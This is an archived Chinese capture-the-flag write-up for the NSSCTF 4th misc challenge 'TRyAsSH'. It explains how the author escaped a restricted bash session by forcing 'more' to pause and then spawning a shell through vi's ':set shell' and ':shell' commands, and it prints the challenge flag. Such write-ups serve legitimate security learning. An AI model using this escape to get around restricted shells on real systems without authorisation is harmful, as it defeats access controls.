---
title: NSSCTF 4th
author: aristore
blog_name: Home | Aristore
blog_url: https://www.aristore.top/
source_url: https://www.aristore.top/posts/NSSCTF4th
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: 通过SSH连接进入rbash环境，利用more命令分页逃逸和vi编辑器提权，最终获取shell读取flag。
license: 版权归原作者所有
content_hash: sha256:e7abd95035ce3dc0cf00cf7f3cf29e31f7bb8e19f2c2900dddf17025d68e3af5
---

> **原文标题**：NSSCTF 4th
> **作者 / 博客**：aristore（[Home | Aristore](https://www.aristore.top/)）
> **原文链接**：<https://www.aristore.top/posts/NSSCTF4th>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# Misc

## TRyAsSH

### Challenge

> nss/20254th

### Solution

本题考点是 rbash 逃逸

一开始拿 nc 连接发现应该改用 ssh 连接（其实看到题目名称早该想到的）

然后根据题目描述 `nss/20254th` 不难想到出题人想表达的是用户名 `nss` 对应的密码是 `20254th`

text

```
1ssh -t nss@node10.anna.nssctf.cn -p 21588
```

连上来之后输出了这些东西然后就立刻断连了

text

```
1Welcome to Ubuntu 20.04.6 LTS (GNU/Linux 5.15.0-142-generic x86_64)
2
3 * Documentation:  https://help.ubuntu.com
4 * Management:     https://landscape.canonical.com
5 * Support:        https://ubuntu.com/pro
6
7This system has been minimized by removing packages and content that are
8not required on a system that users do not log into.
9
10To restore this content, you can run the 'unminimize' command.
11Last login: Sun Aug 24 13:36:41 2025 from 124.240.80.16
12Hello guy. There are to many good challengs in NSSCTF 4th.
13
14Why you still look at this musc game? Please go on.
15
16Bye bye.
```

我当时粗看以为下面的也是机器连接上之后像上半部分一样默认的输出，后来偶然看到提示`i want more and more and more`回来做这道题才发现下半部分的不对劲（唉，这题这么简单早该做出来的）

那就问题就很显然是出在 more 这里了，估计下面这段内容是用 more 读取的（大多数师傅估计都不会把命令行窗口缩得太小吧，因此这一点不太明显），然后要从 more 入手 get shell

题目很可能是设置了 more 读取完文件之后就立即退出，因此很容易想到要把终端窗口的高度调得非常小，小到连那几行欢迎语都放不下，more 命令就不得不停下来，在屏幕底部显示一个 —More— 的提示，就像这样：

text

```
1Hello guy. There are to many good challengs in NSSCTF 4th.
2
3Why you still look at this musc game? Please go on.
4
5--More--(93%)
```

粗略尝试 `!/bin/bash` 和 `!/bin/sh` 都没法直接拿到 shell，于是尝试使用 v 命令启动编辑器

按下 `V` 成功进入了 vi 编辑器，接下来就可以使用 vi 逃逸了，依次输入：

text

```
1:set shell=/bin/sh
2:shell
```

拿到 shell 之后读取根目录下的flag文件即可

![NSSCTF4th-1](./images/01.webp)

flag

```
🚩NSSCTF{e68147f1-e0ef-47a8-a424-3400f85803b1}
```
